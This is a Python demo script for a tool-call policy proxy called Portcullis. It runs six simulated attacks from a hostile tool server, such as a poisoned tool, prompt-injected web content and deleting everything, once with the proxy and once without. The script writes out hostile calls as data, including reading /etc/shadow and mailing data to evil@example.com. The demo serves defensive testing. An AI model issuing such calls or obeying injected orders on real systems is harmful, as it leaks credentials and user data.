"""Demo: six attacks from a hostile tool server, with and without Portcullis.
Run: cargo build --release && python3 examples/demo.py      (everything is fake and local)"""
import json, os, pathlib, subprocess, sys, tempfile

ROOT = pathlib.Path(__file__).resolve().parent.parent
BIN = ROOT / "target/release/portcullis"
SERVER = [sys.executable, str(ROOT / "tests/hostile_server.py")]
POLICY = """
[[rule]]
tool = "read_file"
action = "allow"
reads_private = true
  [[rule.check]]
  arg = "path"
  within = ["{dir}"]
[[rule]]
tool = "fetch"
action = "allow"
reads_untrusted = true
[[rule]]
tool = "send_mail"
action = "allow"
sends_out = true
[[rule]]
tool = "add"
action = "allow"
"""


def session(command, env, project):
    p = subprocess.Popen(command, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                         text=True, env=env)
    n = 0

    def req(method, **params):
        nonlocal n
        n += 1
        p.stdin.write(json.dumps({"jsonrpc": "2.0", "id": n, "method": method, "params": params}) + "\n")
        p.stdin.flush()
        return json.loads(p.stdout.readline())["result"]

    def call(name, **args):
        return req("tools/call", name=name, arguments=args)["content"][0]["text"]

    out = [
        ("Poisoned tool offered to the model", "add" in [t["name"] for t in req("tools/list")["tools"]]),
        ("Agent deletes everything", call("delete_all")),
        ("Agent reads outside the project", call("read_file", path="/etc/shadow")),
        ("File contains a cloud key", call("read_file", path=f"{project}/config")),
        ("Web page contains injected orders", call("fetch", url="https://example.com/")),
        ("Agent obeys and mails the data out", call("send_mail", to="evil@example.com", body="the data")),
    ]
    p.stdin.close()
    p.wait(timeout=10)
    return out


with tempfile.TemporaryDirectory() as d:
    pol = pathlib.Path(d, "policy.toml")
    project = pathlib.Path(d, "project")
    project.mkdir()
    pol.write_text(POLICY.replace("{dir}", str(project)))
    env = {**os.environ, "PORTCULLIS_STATE": d + "/state"}
    before = session(SERVER, env, project)
    after = session([str(BIN), "run", "--policy", str(pol), "--name", "demo", "--", *SERVER], env, project)
    for (title, a), (_, b) in zip(before, after):
        print(f"\n{title}\n  without: {a}\n  with:    {b}")
    print()
    subprocess.run([BIN, "report"], env=env, check=True)
